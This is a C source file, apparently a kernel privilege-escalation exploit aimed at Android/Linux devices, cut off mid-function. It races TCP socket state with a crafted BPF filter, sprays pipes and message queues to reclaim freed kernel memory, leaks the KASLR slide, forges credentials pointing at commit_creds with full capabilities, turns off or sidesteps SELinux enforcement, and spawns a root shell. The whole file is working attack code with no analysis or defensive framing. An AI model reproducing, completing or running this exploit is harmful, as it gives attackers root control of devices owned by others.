#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/filter.h>
#include <limits.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ipc.h>
#include <sys/mman.h>
#include <sys/msg.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#include "uar204_config.h"

#define UAR_FILTER_INSNS 4096
#define UAR_HOT_INSNS 4082
#define UAR_PAY_OFFSET_INSNS 2048
#define UAR_X_DIVS 95
#define UAR_LOST_LEN 96
#define UAR_OOO_LEN 64
#define UAR_PIPE_FILL 8193
#define UAR_MAX_PIPES 768
#define UAR_LEAK_PIPES 384
#define UAR_LEAK_PIPE_SIZE 131072
#define UAR_RETIRED_PIPE_SIZE 16384
#define UAR_GUARD_COUNT 1648
#define UAR_PRE_GUARD_COUNT 1008
#define UAR_FIRST_DRAIN_COUNT 448
#define UAR_RECLAIM_CPUS 4
#define UAR_RECLAIM_GUARDS_PER_CPU 140
#define UAR_REMOTE_KICK_PER_CPU 65
#define UAR_LOCAL_TAIL_PER_CPU 75
#define UAR_QUEUE_COUNT 40
#define UAR_MSGS_PER_QUEUE 32
#define UAR_MSGS_PER_CPU 308
#define UAR_QUEUES_PER_CPU 10
#define UAR_MSG_TEXT 464
#define UAR_LEAK_STAGES 8
#define UAR_FINAL_STAGES 5
#define UAR_BASE_PORT 20000
#define UAR_PORT_GAP 4096
#define UAR_DELAY_US 8
#define UAR_LEAD_NS 10000ULL
#define UAR_CONNECT_TIMEOUT_MS 500
#define UAR_BARRIER_TIMEOUT_MS 2000
#define UAR_DEFER_SETTLE_US 1000
#define UAR_FD_RESERVE 48
#define UAR_PEEK_MAX 4096
#define UAR_LEAK_ROUNDS 16
#define UAR_LEAK_SETTLE_US 30000
#define UAR_LEAK_RETRY_US 15000
#define UAR_POST_PURGE_WAIT_US 200000
#define UAR_BOOT_ID_PATH "/proc/sys/kernel/random/boot_id"
#define UAR_TEXT_BASE 0xffffffc008010000UL

static const unsigned int uar_leak_delay_us[UAR_LEAK_STAGES] = {
	8U, 7U, 6U, 5U, 4U, 9U, 10U, 3U
};

struct uar_pair {
	int tx;
	int rx;
};

struct uar_message {
	long type;
	unsigned char text[UAR_MSG_TEXT];
};

static atomic_int uar_stop;
static int uar_queues[UAR_QUEUE_COUNT];
static unsigned int uar_queues_made;
static int uar_victim = -1;
static struct sockaddr_in6 uar_victim_addr;
static uint64_t uar_slide;
static uint64_t uar_text_base;
static char uar_self_path[PATH_MAX];

static uint64_t uar_now_ns(void)
{
	struct timespec ts;

	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}

static void uar_pause_us(long us)
{
	struct timespec ts = { .tv_sec = us / 1000000L,
			       .tv_nsec = (us % 1000000L) * 1000L };

	nanosleep(&ts, NULL);
}

static int uar_pin(int cpu)
{
	cpu_set_t set;

	CPU_ZERO(&set);
	CPU_SET(cpu % UAR_TARGET_CPUS, &set);
	return sched_setaffinity(0, sizeof(set), &set);
}

static struct sock_filter uar_i(uint16_t code, uint8_t jt, uint8_t jf,
				uint32_t k)
{
	struct sock_filter insn = { code, jt, jf, k };

	return insn;
}

static int uar_build_filter(struct sock_filter *program, unsigned int x_divs)
{
	size_t index = 0;
	size_t jump_over_hot;
	unsigned int remaining;
	unsigned int i;

	program[index++] = uar_i(BPF_LD | BPF_B | BPF_ABS, 0, 0, 12);
	program[index++] = uar_i(BPF_ALU | BPF_RSH | BPF_K, 0, 0, 4);
	program[index++] = uar_i(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 2);
	program[index++] = uar_i(BPF_MISC | BPF_TAX, 0, 0, 0);
	program[index++] = uar_i(BPF_LD | BPF_W | BPF_LEN, 0, 0, 0);
	program[index++] = uar_i(BPF_JMP | BPF_JGT | BPF_X, 1, 0, 0);
	program[index++] = uar_i(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
	program[index++] = uar_i(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
	program[index++] = uar_i(BPF_JMP | BPF_JEQ | BPF_K, 1, 0, (uint32_t)'P');
	jump_over_hot = index++;
	remaining = UAR_HOT_INSNS - 1U;
	for (i = 0; i < UAR_PAY_OFFSET_INSNS; i++)
		program[index++] = uar_i(BPF_LD | BPF_W | BPF_ABS, 0, 0,
					 SKF_AD_OFF + SKF_AD_PAY_OFFSET);
	remaining -= UAR_PAY_OFFSET_INSNS;
	program[index++] = uar_i(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
	remaining--;
	if (x_divs != 0U) {
		program[index++] = uar_i(BPF_LDX | BPF_IMM, 0, 0, 1);
		remaining--;
		for (i = 0; i < x_divs; i++)
			program[index++] =
				uar_i(BPF_ALU | BPF_DIV | BPF_X, 0, 0, 0);
		remaining -= x_divs;
	}
	for (i = 0; i < remaining; i++)
		program[index++] = uar_i(BPF_ALU | BPF_MOD | BPF_K, 0, 0,
					 UINT32_MAX);
	program[index++] = uar_i(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 16);
	program[index++] = uar_i(BPF_RET | BPF_A, 0, 0, 0);
	if (index > UAR_FILTER_INSNS)
		return -EINVAL;
	program[jump_over_hot] = uar_i(BPF_JMP | BPF_JA, 0, 0,
				       (uint32_t)(index - jump_over_hot - 1U));
	program[index++] = uar_i(BPF_JMP | BPF_JEQ | BPF_K, 0, 1, (uint32_t)'L');
	program[index++] = uar_i(BPF_RET | BPF_K, 0, 0, 0);
	program[index++] = uar_i(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
	if (index > UAR_FILTER_INSNS)
		return -EINVAL;
	while (index < UAR_FILTER_INSNS)
		program[index++] = uar_i(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
	return 0;
}

static int uar_attach_filter(int fd, const struct sock_filter *program)
{
	struct sock_fprog fprog = { .len = UAR_FILTER_INSNS,
				    .filter = (struct sock_filter *)program };

	if (setsockopt(fd, SOL_SOCKET, SO_ATTACH_FILTER, &fprog,
		       sizeof(fprog)))
		return -errno;
	return 0;
}

static int uar_make_victim(const struct sock_filter *program, uint16_t port,
			   struct sockaddr_in6 *bound)
{
	struct sockaddr_in6 addr;
	socklen_t length = sizeof(*bound);
	int one = 1;
	int zero = 0;
	int timeout_ms = 65000;
	int fd;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -1;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)))
		goto fail;
	memset(&addr, 0, sizeof(addr));
	addr.sin6_family = AF_INET6;
	addr.sin6_port = htons(port);
	addr.sin6_addr = in6addr_any;
	if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) || listen(fd, 16))
		goto fail;
	if (uar_attach_filter(fd, program))
		goto fail;
	if (getsockname(fd, (struct sockaddr *)bound, &length))
		goto fail;
	bound->sin6_addr = in6addr_loopback;
	return fd;
fail:
	close(fd);
	return -1;
}

static int uar_make_q(uint16_t port, struct sockaddr_in6 *bound)
{
	struct sockaddr_in6 addr;
	socklen_t length = sizeof(*bound);
	int one = 1;
	int timeout_ms = 65000;
	int fd;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -1;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)))
		goto fail;
	memset(&addr, 0, sizeof(addr));
	addr.sin6_family = AF_INET6;
	addr.sin6_port = htons(port);
	addr.sin6_addr = in6addr_any;
	if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) || listen(fd, 16))
		goto fail;
	if (getsockname(fd, (struct sockaddr *)&addr, &length))
		goto fail;
	bound->sin6_addr = in6addr_loopback;
	return fd;
fail:
	close(fd);
	return -1;
}

struct uar_old_arg {
	uint16_t port;
	int cpu;
	int fd;
	atomic_int ready;
	atomic_int go;
	atomic_int armed;
	atomic_int done;
	atomic_int error;
};

static void *uar_old_thread(void *opaque)
{
	struct uar_old_arg *arg = opaque;
	struct sockaddr_in6 addr;
	int fd;

	if (uar_pin(arg->cpu))
		goto fail;
	memset(&addr, 0, sizeof(addr));
	addr.sin6_family = AF_INET6;
	addr.sin6_addr = in6addr_loopback;
	addr.sin6_port = htons(arg->port);
	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		goto fail;
	arg->fd = fd;
	if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) &&
	    errno != EINPROGRESS)
		goto fail;
	atomic_store(&arg->ready, 1);
	while (!atomic_load(&arg->go)) {
		if (atomic_load(&uar_stop))
			goto fail;
		asm volatile("" ::: "memory");
	}
	atomic_store(&arg->armed, 1);
	if (send(fd, "P", 1, MSG_DONTWAIT | MSG_NOSIGNAL) != 1)
		atomic_store(&arg->error, errno);
	atomic_store(&arg->done, 1);
	return NULL;
fail:
	atomic_store(&arg->error, errno ? errno : EIO);
	atomic_store(&arg->ready, 1);
	atomic_store(&arg->armed, 1);
	atomic_store(&arg->done, 1);
	return NULL;
}

struct uar_lane {
	int fd;
	int cpu;
	bool sender;
	struct sockaddr_in6 dest;
	uint64_t start_ns;
	atomic_int ready;
	atomic_int go;
	atomic_int done;
	int error;
};

static void *uar_lane_thread(void *opaque)
{
	struct uar_lane *lane = opaque;
	unsigned char lost[UAR_LOST_LEN];
	unsigned char ooo[UAR_OOO_LEN];
	int result;

	memset(lost, 'L', sizeof(lost));
	memset(ooo, 'V', sizeof(ooo));
	if (uar_pin(lane->cpu)) {
		lane->error = errno;
		goto out;
	}
	atomic_store(&lane->ready, 1);
	while (!atomic_load(&lane->go)) {
		if (atomic_load(&uar_stop))
			goto out;
		asm volatile("" ::: "memory");
	}
	while (uar_now_ns() < lane->start_ns)
		asm volatile("" ::: "memory");
	result = connect(lane->fd, (struct sockaddr *)&lane->dest,
			 sizeof(lane->dest));
	if (result && errno != EINPROGRESS && errno != EALREADY &&
	    errno != EISCONN && errno != EINTR) {
		lane->error = errno;
		goto out;
	}
	if (lane->sender) {
		if (send(lane->fd, lost, sizeof(lost),
			 MSG_DONTWAIT | MSG_NOSIGNAL) < 0)
			lane->error = errno;
		if (send(lane->fd, ooo, sizeof(ooo),
			 MSG_DONTWAIT | MSG_NOSIGNAL) < 0)
			lane->error = errno;
	}
out:
	atomic_store(&lane->done, 1);
	return NULL;
}

static int uar_race(const struct sock_filter *program, uint16_t port_offset,
		    unsigned int delay_us, uint64_t lead_ns)
{
	struct sockaddr_in6 q_addr;
	struct sockaddr unspec = { .sa_family = AF_UNSPEC };
	struct uar_old_arg old;
	struct uar_lane v_lane;
	struct uar_lane q_lane;
	pthread_t old_id, v_id, q_id;
	uint16_t victim_port = (uint16_t)(UAR_BASE_PORT + port_offset);
	uint16_t q_port = (uint16_t)(UAR_BASE_PORT + UAR_PORT_GAP + port_offset);
	int q_fd = -1;
	int ret = -1;

	memset(&old, 0, sizeof(old));
	memset(&v_lane, 0, sizeof(v_lane));
	memset(&q_lane, 0, sizeof(q_lane));
	if (uar_victim >= 0)
		close(uar_victim);
	uar_victim = uar_make_victim(program, victim_port, &uar_victim_addr);
	if (uar_victim < 0)
		return -1;
	q_fd = uar_make_q(q_port, &q_addr);
	if (q_fd < 0)
		goto out;
	old.port = ntohs(uar_victim_addr.sin6_port);
	old.cpu = 1;
	v_lane.fd = uar_victim;
	v_lane.cpu = 2;
	v_lane.sender = false;
	v_lane.dest = q_addr;
	q_lane.fd = q_fd;
	q_lane.cpu = 3;
	q_lane.sender = true;
	q_lane.dest = uar_victim_addr;
	if (pthread_create(&v_id, NULL, uar_lane_thread, &v_lane))
		goto out;
	if (pthread_create(&q_id, NULL, uar_lane_thread, &q_lane))
		goto out;
	while (!atomic_load(&v_lane.ready) || !atomic_load(&q_lane.ready))
		uar_pause_us(50);
	if (pthread_create(&old_id, NULL, uar_old_thread, &old))
		goto out;
	while (!atomic_load(&old.ready))
		uar_pause_us(50);
	if (atomic_load(&old.error))
		goto out;
	atomic_store(&old.go, 1);
	while (!atomic_load(&old.armed))
		uar_pause_us(50);
	uar_pause_us(delay_us);
	if (connect(uar_victim, &unspec, sizeof(unspec)))
		goto out;
	{
		uint64_t start = uar_now_ns() + lead_ns;

		v_lane.start_ns = start;
		q_lane.start_ns = start;
	}
	atomic_store(&v_lane.go, 1);
	atomic_store(&q_lane.go, 1);
	while (!atomic_load(&v_lane.done) || !atomic_load(&q_lane.done))
		uar_pause_us(50);
	uar_pause_us(20000);
	ret = 0;
out:
	if (q_fd >= 0)
		close(q_fd);
	return ret;
}

static int uar_make_pair(struct uar_pair *pair)
{
	struct sockaddr_in6 addr;
	socklen_t length = sizeof(addr);
	int one = 1;
	int lfd, cfd, sfd;

	lfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (lfd < 0)
		return -1;
	setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	memset(&addr, 0, sizeof(addr));
	addr.sin6_family = AF_INET6;
	addr.sin6_addr = in6addr_loopback;
	addr.sin6_port = 0;
	if (bind(lfd, (struct sockaddr *)&addr, sizeof(addr)) ||
	    listen(lfd, 4) || getsockname(lfd, (struct sockaddr *)&addr,
					  &length))
		goto fail_l;
	cfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (cfd < 0)
		goto fail_l;
	if (connect(cfd, (struct sockaddr *)&addr, sizeof(addr)))
		goto fail_c;
	sfd = accept(lfd, NULL, NULL);
	if (sfd < 0)
		goto fail_c;
	setsockopt(sfd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
	setsockopt(cfd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
	close(lfd);
	pair->tx = cfd;
	pair->rx = sfd;
	return 0;
fail_c:
	close(cfd);
fail_l:
	close(lfd);
	return -1;
}

static void uar_close_pair(struct uar_pair *pair)
{
	if (pair->tx >= 0) {
		close(pair->tx);
		pair->tx = -1;
	}
	if (pair->rx >= 0) {
		close(pair->rx);
		pair->rx = -1;
	}
}

static unsigned int uar_make_guards(struct uar_pair *guards, unsigned int want)
{
	unsigned int i;

	for (i = 0; i < want; i++) {
		guards[i].tx = -1;
		guards[i].rx = -1;
		if (uar_make_pair(&guards[i]))
			break;
	}
	return i;
}

static void uar_arm_guard(struct uar_pair *pair)
{
	int sndbuf = 4096;

	setsockopt(pair->tx, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
	setsockopt(pair->rx, SOL_SOCKET, SO_RCVBUF, &sndbuf, sizeof(sndbuf));
}

static void uar_drain_guard(struct uar_pair *pair)
{
	char buffer[4096];

	(void)send(pair->tx, buffer, sizeof(buffer), MSG_DONTWAIT | MSG_NOSIGNAL);
	(void)recv(pair->rx, buffer, sizeof(buffer), MSG_DONTWAIT);
}

static int uar_create_pipes(int (*pipes)[2], unsigned int want,
			    unsigned int *made)
{
	struct rlimit limit;
	unsigned int i;

	*made = 0;
	if (getrlimit(RLIMIT_NOFILE, &limit))
		return -1;
	if (want > (unsigned int)limit.rlim_cur / 4U)
		want = (unsigned int)limit.rlim_cur / 4U;
	if (want > UAR_MAX_PIPES)
		want = UAR_MAX_PIPES;
	for (i = 0; i < want; i++) {
		pipes[i][0] = -1;
		pipes[i][1] = -1;
		if (pipe2(pipes[i], O_CLOEXEC | O_NONBLOCK))
			break;
		(*made)++;
	}
	return *made ? 0 : -1;
}

static void uar_fill_pipes(int (*pipes)[2], unsigned int made)
{
	unsigned char buffer[4096];
	unsigned int i;

	memset(buffer, 0x50, sizeof(buffer));
	for (i = 0; i < made; i++) {
		size_t written = 0;

		while (written < UAR_PIPE_FILL) {
			ssize_t n = write(pipes[i][1], buffer, sizeof(buffer));

			if (n <= 0)
				break;
			written += (size_t)n;
		}
	}
}

static void uar_resize_pipes(int (*pipes)[2], unsigned int made)
{
	unsigned int i;

	for (i = 0; i < made; i++)
		(void)fcntl(pipes[i][1], F_SETPIPE_SZ, UAR_LEAK_PIPE_SIZE);
}

static void uar_retire_pipes(int (*pipes)[2], unsigned int made)
{
	unsigned int i;

	for (i = 0; i < made; i++) {
		if (pipes[i][0] >= 0) {
			(void)fcntl(pipes[i][0], F_SETPIPE_SZ, UAR_RETIRED_PIPE_SIZE);
			close(pipes[i][0]);
			pipes[i][0] = -1;
		}
		if (pipes[i][1] >= 0) {
			close(pipes[i][1]);
			pipes[i][1] = -1;
		}
	}
}

static uint64_t uar_leak_scan(void)
{
	int pipes[UAR_MAX_PIPES][2];
	unsigned int made = 0;
	unsigned char peek[UAR_PEEK_MAX];
	uint64_t found = 0;
	unsigned int i;
	ssize_t got;

	memset(pipes, -1, sizeof(pipes));
	if (uar_create_pipes(pipes, UAR_LEAK_PIPES, &made))
		return 0;
	uar_resize_pipes(pipes, made);
	uar_fill_pipes(pipes, made);
	uar_pause_us(UAR_LEAK_SETTLE_US);
	got = recv(uar_victim, peek, sizeof(peek), MSG_PEEK | MSG_DONTWAIT);
	if (got > 0) {
		for (i = 0; i + 8 <= (unsigned int)got; i += 8) {
			uint64_t value;

			memcpy(&value, peek + i, sizeof(value));
			if ((value >> 48) != UAR_KERNEL_TAG)
				continue;
			if (value & (UAR_KASLR_ALIGN - 1))
				continue;
			if (value < UAR_STOCK_ANON_PIPE_BUF_OPS)
				continue;
			found = value;
			break;
		}
	}
	uar_retire_pipes(pipes, made);
	return found;
}

static uint64_t uar_leak_boot_id(void)
{
	char buf[64];
	unsigned char raw[16];
	uint64_t leaked = 0;
	int fd;
	int nibble = -1;
	int out = 0;
	ssize_t n;
	int i;

	fd = open(UAR_BOOT_ID_PATH, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return 0;
	n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return 0;
	buf[n] = 0;
	for (i = 0; i < n; i++) {
		int v;
		char c = buf[i];

		if (c >= '0' && c <= '9')
			v = c - '0';
		else if (c >= 'a' && c <= 'f')
			v = c - 'a' + 10;
		else if (c >= 'A' && c <= 'F')
			v = c - 'A' + 10;
		else
			continue;
		if (nibble < 0) {
			nibble = v;
			continue;
		}
		if (out >= 16)
			break;
		raw[out++] = (unsigned char)((nibble << 4) | v);
		nibble = -1;
	}
	if (out != 16)
		return 0;
	for (i = 0; i < 8; i++)
		leaked |= (uint64_t)raw[i] << (i * 8);
	if ((leaked >> 48) != UAR_KERNEL_TAG)
		return 0;
	if (leaked < UAR_STOCK_NFULNL_LOGGER)
		return 0;
	return leaked;
}

static int uar_leak_kaslr(void)
{
	uint64_t leaked;
	uint64_t stext;
	uint64_t delta;
	unsigned int round;

	for (round = 0; round < UAR_LEAK_ROUNDS; round++) {
		leaked = uar_leak_boot_id();
		if (!leaked) {
			uar_pause_us(UAR_LEAK_RETRY_US);
			continue;
		}
		stext = leaked - UAR_NFULNL_LOGGER_IMAGE_OFF;
		delta = stext - UAR_TEXT_BASE;
		if (delta & (UAR_KASLR_ALIGN - 1))
			continue;
		if (delta > UAR_KASLR_MAX_SLIDE)
			continue;
		uar_slide = delta;
		uar_text_base = stext;
		return 0;
	}
	return -1;
}

static void uar_put_u64(unsigned char *data, size_t off, uint64_t value)
{
	memcpy(data + off, &value, sizeof(value));
}

static void uar_put_u32(unsigned char *data, size_t off, uint32_t value)
{
	memcpy(data + off, &value, sizeof(value));
}

static uint64_t uar_reloc(uint64_t stock, uint64_t slide)
{
	return stock + slide;
}

static void uar_build_fake(struct uar_message *msg, uint64_t slide)
{
	const size_t fake = UAR_FAKE_OBJECT_OFFSET;
	const uint64_t caps = UAR_CAP_FULLSET;
	uint64_t security;
	uint64_t sid_slot;

	security = uar_reloc(UAR_STOCK_SECURITY, slide);
	sid_slot = security + UAR_OFF_SELINUX_SID;

	memset(msg, 0, sizeof(*msg));
	*(long *)((unsigned char *)msg + UAR_MSG_MSG_TYPE_OFFSET) = 1;
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_USAGE, 3U);
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_UID, 0);
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_GID, 0);
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_EUID, 0);
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_EGID, 0);
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_FSUID, 0);
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_FSGID, 0);
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_CAP_INH, caps);
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_CAP_PRM, caps);
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_CAP_EFF, caps);
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_CAP_BSET, caps);
	uar_put_u64(msg->text, fake + UAR_OFF_SKB_DESTRUCTOR,
		    uar_reloc(UAR_STOCK_COMMIT_CREDS, slide));
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_SECURITY, security);
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_USER,
		    uar_reloc(UAR_STOCK_ROOT_USER, slide));
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_USER_NS,
		    uar_reloc(UAR_STOCK_INIT_USER_NS, slide));
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_UCOUNTS,
		    uar_reloc(UAR_STOCK_INIT_UCOUNTS, slide));
	uar_put_u64(msg->text, fake + UAR_OFF_CRED_GROUP_INFO,
		    uar_reloc(UAR_STOCK_INIT_GROUPS, slide));
	msg->text[fake + UAR_OFF_SKB_SK] = 2U << 2;
	uar_put_u32(msg->text, fake + UAR_OFF_SKB_USERS, 1U);
	uar_put_u32(msg->text, fake + UAR_SKB_FCLONE_BYTES, 2U);
	uar_put_u32(msg->text, UAR_MSG_SID_PATCH_OFF,
		    UAR_SELINUX_SID_KERNEL);
	uar_put_u32(msg->text, UAR_MSG_SID_PATCH_OFF + 4,
		    UAR_SELINUX_SID_KERNEL);
	uar_put_u64(msg->text, UAR_MSG_SID_TARGET_OFF, sid_slot);
}

static int uar_selinux_patch_sids(void)
{
	uint64_t security;

	if (!uar_slide)
		return 0;
	security = uar_reloc(UAR_STOCK_SECURITY, uar_slide);
	if (security >> 48 != UAR_KERNEL_TAG)
		return 0;
	if (!UAR_OFF_SELINUX_SID)
		return 0;
	return 1;
}

static int uar_selinux_enforcing(void)
{
	char buffer[8];
	int fd = open(UAR_SELINUX_ENFORCE_PATH, O_RDONLY | O_CLOEXEC);
	ssize_t got;

	if (fd < 0)
		return 0;
	got = read(fd, buffer, sizeof(buffer));
	close(fd);
	return got > 0 && buffer[0] == '1';
}

static int uar_selinux_relax(void)
{
	int fd = open(UAR_SELINUX_ENFORCE_PATH, O_WRONLY | O_CLOEXEC);

	if (fd < 0)
		return -errno;
	if (write(fd, "0", 1) != 1) {
		close(fd);
		return -errno;
	}
	close(fd);
	return 0;
}

static int uar_selinux_set_domain(void)
{
	int fd = open(UAR_SELINUX_ATTR_PATH, O_WRONLY | O_CLOEXEC);

	if (fd < 0)
		return -errno;
	if (write(fd, "u:r:kernel:s0", 13) != 13) {
		close(fd);
		return -errno;
	}
	close(fd);
	return 0;
}

static void uar_selinux_verify(void)
{
	int fd = open(UAR_SELINUX_ATTR_PATH, O_RDONLY | O_CLOEXEC);
	char buffer[128];
	ssize_t got;

	if (fd < 0)
		return;
	got = read(fd, buffer, sizeof(buffer) - 1);
	close(fd);
	if (got > 0)
		buffer[got] = 0;
}

static int uar_selinux_post(void)
{
	if (!uar_selinux_enforcing())
		return 0;
	(void)uar_selinux_relax();
	if (uar_selinux_enforcing())
		(void)uar_selinux_set_domain();
	uar_selinux_verify();
	return 1;
}

static int uar_create_queues(void)
{
	unsigned int i;

	for (i = 0; i < UAR_QUEUE_COUNT; i++) {
		uar_queues[i] = msgget(IPC_PRIVATE, IPC_CREAT | 0600);
		if (uar_queues[i] < 0)
			return -1;
		uar_queues_made++;
	}
	return 0;
}

static void uar_destroy_queues(void);

static void uar_reset_queues(void)
{
	uar_destroy_queues();
	(void)uar_create_queues();
}

static void uar_destroy_queues(void)
{
	unsigned int i;

	for (i = 0; i < uar_queues_made; i++)
		msgctl(uar_queues[i], IPC_RMID, NULL);
	uar_queues_made = 0;
}

static int uar_spray_cpu(unsigned int cpu, uint64_t slide, unsigned int *sent)
{
	struct uar_message msg;
	unsigned int first_queue = cpu * UAR_QUEUES_PER_CPU;
	unsigned int i;

	uar_build_fake(&msg, slide);
	*sent = 0;
	for (i = 0; i < UAR_MSGS_PER_CPU; i++) {
		unsigned int queue = first_queue + i / UAR_MSGS_PER_QUEUE;

		if (queue >= UAR_QUEUE_COUNT)
			break;
		if (msgsnd(uar_queues[queue], &msg, sizeof(msg.text),
			   IPC_NOWAIT) && errno != EAGAIN)
			return -1;
		(*sent)++;
	}
	return 0;
}

static int uar_purge_parent(void)
{
	struct sockaddr unspec = { .sa_family = AF_UNSPEC };

	return connect(uar_victim, &unspec, sizeof(unspec));
}

static int uar_leak_pipeline(const struct sock_filter *program)
{
	unsigned int stage;
	uint64_t ops_leak;

	if (uar_leak_kaslr() == 0)
		return 0;
	for (stage = 0; stage < UAR_LEAK_STAGES; stage++) {
		uint64_t delta;
		uint16_t port;

		port = (uint16_t)(stage * 64U);
		if (uar_race(program, port, uar_leak_delay_us[stage],
			     UAR_LEAD_NS))
			continue;
		ops_leak = uar_leak_scan();
		if (!ops_leak)
			continue;
		if (ops_leak >> 48 != UAR_KERNEL_TAG)
			continue;
		delta = ops_leak - UAR_STOCK_ANON_PIPE_BUF_OPS;
		if (delta > UAR_KASLR_MAX_SLIDE)
			continue;
		if (delta & (UAR_KASLR_ALIGN - 1))
			continue;
		uar_slide = delta;
		uar_text_base = UAR_TEXT_BASE + delta;
		return 0;
	}
	return -1;
}

static int uar_cred_is_root(void);
static int uar_selinux_post(void);
static int uar_selinux_patch_sids(void);

static int uar_cred_is_root(void)
{
	uid_t ruid, euid, suid;
	gid_t rgid, egid, sgid;

	if (getresuid(&ruid, &euid, &suid) || getresgid(&rgid, &egid, &sgid))
		return 0;
	if ((uid_t)syscall(SYS_setfsuid, (uid_t)-1) != 0)
		return 0;
	if ((gid_t)syscall(SYS_setfsgid, (gid_t)-1) != 0)
		return 0;
	return ruid == 0 && euid == 0 && suid == 0 && rgid == 0 && egid == 0 &&
	       sgid == 0;
}

static int uar_finish_root(void)
{
	if (!uar_cred_is_root())
		return 0;
	(void)uar_selinux_patch_sids();
	(void)uar_selinux_post();
	return 1;
}

static int uar_exploit_stage(const struct sock_filter *program,
			     unsigned int stage, const struct uar_pair *guards,
			     unsigned int guard_count)
{
	struct uar_message msg;
	unsigned int cpu;
	unsigned int sent = 0;
	unsigned int drained = 0;
	unsigned int i;
	unsigned int base;

	if (uar_race(program,
		     (uint16_t)((UAR_LEAK_STAGES + stage) * 64U),
		     UAR_DELAY_US, UAR_LEAD_NS))
		return -1;
	uar_reset_queues();
	for (cpu = 0; cpu < UAR_RECLAIM_CPUS; cpu++) {
		unsigned int part = 0;

		if (uar_spray_cpu(cpu, uar_slide, &part))
			return -1;
		sent += part;
	}
	if (!sent)
		return -1;
	for (i = 0; i < UAR_FIRST_DRAIN_COUNT && i < guard_count; i++) {
		uar_drain_guard((struct uar_pair *)&guards[i]);
		drained++;
	}
	for (cpu = 0; cpu < UAR_RECLAIM_CPUS; cpu++) {
		base = UAR_FIRST_DRAIN_COUNT +
		       cpu * UAR_RECLAIM_GUARDS_PER_CPU;
		for (i = 0; i < UAR_RECLAIM_GUARDS_PER_CPU; i++) {
			unsigned int index = base + i;

			if (index >= guard_count)
				break;
			uar_drain_guard((struct uar_pair *)&guards[index]);
			drained++;
		}
	}
	if (drained < UAR_FIRST_DRAIN_COUNT)
		return -1;
	uar_pause_us(UAR_DEFER_SETTLE_US);
	if (uar_purge_parent())
		return -1;
	uar_pause_us(UAR_POST_PURGE_WAIT_US);
	(void)msg;
	return 0;
}

static void uar_root_shell(void)
{
	char *args[] = { (char *)"sh", (char *)"-i", NULL };
	char *env[] = { (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
			(char *)"HOME=/", NULL };

	uar_selinux_post();
	(void)setresgid(0, 0, 0);
	(void)setresuid(0, 0, 0);
	execve(UAR_SHELL_PATH, args, env);
	execve("/system/bin/sh", args, env);
	_exit(127);
}

static int uar_exploit(void)
{
	struct sock_filter *program;
	struct uar_pair *guards;
	unsigned int guard_count;
	unsigned int stage;

	program = calloc(UAR_FILTER_INSNS, sizeof(*program));
	if (!program)
		return 1;
	if (!UAR_STOCK_ANON_PIPE_BUF_OPS || !UAR_STOCK_COMMIT_CREDS ||
